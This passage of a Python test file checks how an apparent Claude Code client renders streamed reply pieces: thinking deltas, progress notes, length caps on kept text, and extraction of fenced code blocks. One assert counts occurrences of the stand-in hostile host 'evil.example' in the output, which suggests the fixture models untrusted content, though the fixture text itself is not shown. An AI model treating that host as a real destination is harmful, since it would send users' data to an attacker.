                # Pieces that say nothing, or are of what claude thinks,
                # are owed no reply either
                told.clear()
                with written() as lines:
                    replies.piece(piece("message_start", message={"id": "msg_1"}))
                    replies.piece(start)
                    replies.piece(stop)
                    replies.whole(whole(other))
                    replies.thinking = ThinkingShown.WHOLE
                    empty = {"type": "thinking", "thinking": ""}
                    replies.piece(piece("content_block_start", content_block=empty))
                    delta = {"type": "thinking_delta", "thinking": "Hm."}
                    replies.piece(piece("content_block_delta", delta=delta))
                    replies.piece(stop)
                    replies.whole(whole(other))
                    # Its own whole is, as before
                    replies.whole(whole("Something else.", "thinking"))
                assert "\n".join(lines).count("evil.example") == 2
                assert "Something else." not in "\n".join(lines)
                assert [text for text, _, _ in told] == [other, other]

    def test_no_more_of_what_was_written_is_kept_than_so_much(self):
        told: list[tuple[str, bool, bool]] = []
        replies = replying.ReplyStream(
            page(Layout()), lambda: None, lambda *reply: told.append(reply)
        )
        start = piece("content_block_start", content_block={"type": "text"})
        long = "x" * (replying.MOST_TOLD // 2) + "\n"
        with written():
            replies.piece(piece("message_start", message={"id": "m1"}))
            replies.piece(start)
            for _ in range(3):
                replies.piece(piece("content_block_delta", delta={"text": long}))
            replies.piece(piece("content_block_stop"))
            # Its whole says the same as far as it is kept: passed over
            said = message("assistant", {"type": "text", "text": long * 3})
            said["message"]["id"] = "m1"
            replies.whole(said)
            # The blocks of one message that wait for their whole, each
            # by a digest, no more of them than so many
            for _ in range(replying.MOST_OWED + 10):
                replies.piece(start)
        ((text, whole, cut),) = told
        assert (len(text), whole, cut) == (replying.MOST_TOLD, False, False)
        assert len(replies._owed["m1"]) == replying.MOST_OWED
        assert all(not one.pieces for one in replies._owed["m1"])

    def test_progress_notes_are_shown_under_a_line_of_their_own_without_thinking(self):
        # Asked for no summary, Claude Code asks for claude's notes
        # between its calls, and tells each piece and whole of them
        # under that display: shown, the rest of its thinking is not
        replies, _ = self.stream(Layout(compact=True, colour=True))
        assert replies.thinking is ThinkingShown.NOTES
        thought = {"type": "thinking", "thinking": "", "signature": ""}
        note = "Found the bug in parse(), fixing it next."
        delta = {"type": "thinking_delta", "thinking": note}
        with written() as lines:
            replies.piece(piece("message_start", message={"id": "m1"}), "updates")
            started = piece("content_block_start", content_block=thought)
            replies.piece(started, "updates")
            replies.piece(piece("content_block_delta", delta=delta), "updates")
            replies.piece(piece("content_block_stop"))
            # Its whole is passed over, the pieces were written
            whole = {"type": "thinking", "thinking": note}
            told = message(
                "assistant", whole, message={"id": "m1"}, thinking_display="updates"
            )
            replies.whole(told)
        plain_lines = [re.sub(r"\x1b\[[0-9;]*m", "", line) for line in lines]
        assert re.search(r"claude   progress$", plain_lines[1])
        assert plain_lines[2:] == [f"| {note}", ""]
        # Dimmed as thinking is
        assert replying.painted(replying.THINKING_STYLE, note) in lines[2]
        # A summary told under another display is not shown, nor a note
        # with no text, whole or in pieces
        with written() as lines:
            replies.piece(piece("message_start", message={"id": "m2"}), "summarized")
            replies.piece(started, "summarized")
            replies.piece(piece("content_block_delta", delta=delta), "summarized")
            replies.piece(piece("content_block_stop"))
            replies.whole(message("assistant", whole, thinking_display="summarized"))
            replies.whole(message("assistant", whole))
            replies.piece(piece("message_start", message={"id": "m3"}), "updates")
            replies.piece(started, "updates")
            replies.piece(piece("content_block_stop"))
            empty = {"type": "thinking", "thinking": "", "signature": "s"}
            replies.whole(
                message(
                    "assistant", empty, message={"id": "m3"}, thinking_display="updates"
                )
            )
        assert lines == []
        # Told whole alone, written whole
        with written() as lines:
            replies.whole(message("assistant", whole, thinking_display="updates"))
        plain_lines = [re.sub(r"\x1b\[[0-9;]*m", "", line) for line in lines]
        assert re.search(r"claude   progress$", plain_lines[0])
        assert plain_lines[1:] == [f"| {note}", ""]

    def test_the_blocks_of_code_of_a_reply_are_as_written_between_their_fences(self):
        text = (
            "Run this:\n```sh\nmake test\n  make lint\n```\nthen\n"
            "~~~\nnot ``` closed\n~~~~\n````\nlast\n"
        )
        assert replying.code_blocks(text) == [
            "make test\n  make lint",
            "not ``` closed",
            "last",
        ]
        assert replying.code_blocks("no code at all") == []
